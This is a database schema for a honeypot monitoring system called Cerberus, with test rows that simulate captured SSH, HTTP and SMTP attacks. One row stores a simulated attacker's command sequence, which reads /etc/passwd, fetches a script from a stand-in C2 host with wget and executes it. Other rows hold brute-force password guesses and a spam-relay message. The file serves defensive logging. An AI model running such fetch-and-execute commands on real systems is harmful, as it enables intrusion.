-- ============================================================
-- Cerberus — Database Schema (Production)
-- ============================================================

CREATE EXTENSION IF NOT EXISTS timescaledb;

-- -------- SECURITY EVENTS (main table) --------
CREATE TABLE IF NOT EXISTS security_events (
    event_id             UUID PRIMARY KEY,
    timestamp            TIMESTAMPTZ NOT NULL,
    sensor_id            VARCHAR(50) NOT NULL,
    sensor_location      VARCHAR(50),
    source_ip            VARCHAR(45) NOT NULL,
    attacker_country     VARCHAR(100),
    vector               VARCHAR(20) NOT NULL,
    interaction_level    VARCHAR(20),
    username_attempted   TEXT,
    password_attempted   TEXT,
    commands_executed    JSONB,
    files_dropped        JSONB
);

CREATE INDEX IF NOT EXISTS idx_security_events_timestamp ON security_events (timestamp DESC);
CREATE INDEX IF NOT EXISTS idx_security_events_source_ip ON security_events (source_ip);
CREATE INDEX IF NOT EXISTS idx_security_events_vector ON security_events (vector);
CREATE INDEX IF NOT EXISTS idx_security_events_sensor ON security_events (sensor_id);

-- -------- SENSOR HEARTBEATS --------
CREATE TABLE IF NOT EXISTS sensor_heartbeats (
    sensor_id   VARCHAR(50) PRIMARY KEY,
    last_seen   TIMESTAMPTZ NOT NULL DEFAULT NOW()
);

-- -------- USERS (email recipients) --------
CREATE TABLE IF NOT EXISTS public.users (
    id      SERIAL PRIMARY KEY,
    email   TEXT NOT NULL UNIQUE
);

-- -------- Add your emails here --------
INSERT INTO public.users (email) VALUES
    ('admin@example.com')
ON CONFLICT (email) DO NOTHING;

-- ============================================================
-- TEST DATA — simulating actual captured attacks
-- ============================================================

INSERT INTO security_events (
    event_id, timestamp, sensor_id, sensor_location,
    source_ip, attacker_country, vector, interaction_level,
    username_attempted, password_attempted,
    commands_executed, files_dropped
) VALUES

-- SSH low interaction — brute force from Russia
(gen_random_uuid(), NOW() - INTERVAL '2 hours', 'ssh-low-ma-1', 'Agadir',
 '185.220.101.47', 'Russia', 'ssh', 'low',
 'root', 'admin123', '[]'::jsonb, '[]'::jsonb),

(gen_random_uuid(), NOW() - INTERVAL '2 hours' + INTERVAL '3 seconds', 'ssh-low-ma-1', 'Agadir',
 '185.220.101.47', 'Russia', 'ssh', 'low',
 'root', 'toor', '[]'::jsonb, '[]'::jsonb),

(gen_random_uuid(), NOW() - INTERVAL '2 hours' + INTERVAL '6 seconds', 'ssh-low-ma-1', 'Agadir',
 '185.220.101.47', 'Russia', 'ssh', 'high',
 'root', '123456', '[]'::jsonb, '[]'::jsonb),

-- SSH high interaction (Cowrie) — Chinese attacker entering and exploring
(gen_random_uuid(), NOW() - INTERVAL '90 minutes', 'ssh-cowrie-ma-1', 'Agadir',
 '103.25.11.82', 'China', 'ssh', 'shell',
 'root', 'P@ssw0rd2024', '[]'::jsonb, '[]'::jsonb),

(gen_random_uuid(), NOW() - INTERVAL '89 minutes', 'ssh-cowrie-ma-1', 'Agadir',
 '103.25.11.82', 'China', 'ssh', 'high',
 'root', 'P@ssw0rd2024',
 '["whoami", "uname -a", "cat /etc/passwd", "wget http://malware-c2.net/payload.sh", "chmod +x payload.sh", "./payload.sh"]'::jsonb,
 '["payload.sh"]'::jsonb),

-- HTTP low interaction — automated scan from USA
(gen_random_uuid(), NOW() - INTERVAL '45 minutes', 'http-low-ma-1', 'Agadir',
 '45.33.32.156', 'United States', 'http', 'low',
 'admin', 'admin', '[]'::jsonb, '[]'::jsonb),

(gen_random_uuid(), NOW() - INTERVAL '44 minutes', 'http-low-ma-1', 'Agadir',
 '45.33.32.156', 'United States', 'http', 'low',
 'admin', 'password123', '[]'::jsonb, '[]'::jsonb),

(gen_random_uuid(), NOW() - INTERVAL '43 minutes', 'http-low-ma-1', 'Agadir',
 '45.33.32.156', 'United States', 'http', 'high',
 'admin.infosat', 'Infosat@2024', '[]'::jsonb, '[]'::jsonb),

-- SMTP — spam relay attempt from Brazil
(gen_random_uuid(), NOW() - INTERVAL '20 minutes', 'smtp-ma-1', 'Agadir',
 '186.202.45.19', 'Brazil', 'smtp', 'low',
 'admin@infosat.ma', 'admin2024',
 '["MAIL FROM: promo@fakepharma.biz", "RCPT TO: victim@infosat.ma", "DATA: Subject: You won a prize! Click http://scam-link.biz/claim"]'::jsonb,
 '[]'::jsonb),

-- Recent attack — Localhost (tests)
(gen_random_uuid(), NOW() - INTERVAL '5 minutes', 'ssh-low-ma-1', 'Agadir',
 '127.0.0.1', 'Localhost', 'ssh', 'low',
 'root', 'test123', '[]'::jsonb, '[]'::jsonb);

-- -------- Register sensors as active --------
INSERT INTO sensor_heartbeats (sensor_id, last_seen) VALUES
    ('ssh-low-ma-1', NOW()),
    ('ssh-cowrie-ma-1', NOW()),
    ('http-low-ma-1', NOW()),
    ('smtp-ma-1', NOW())
ON CONFLICT (sensor_id) DO UPDATE SET last_seen = NOW();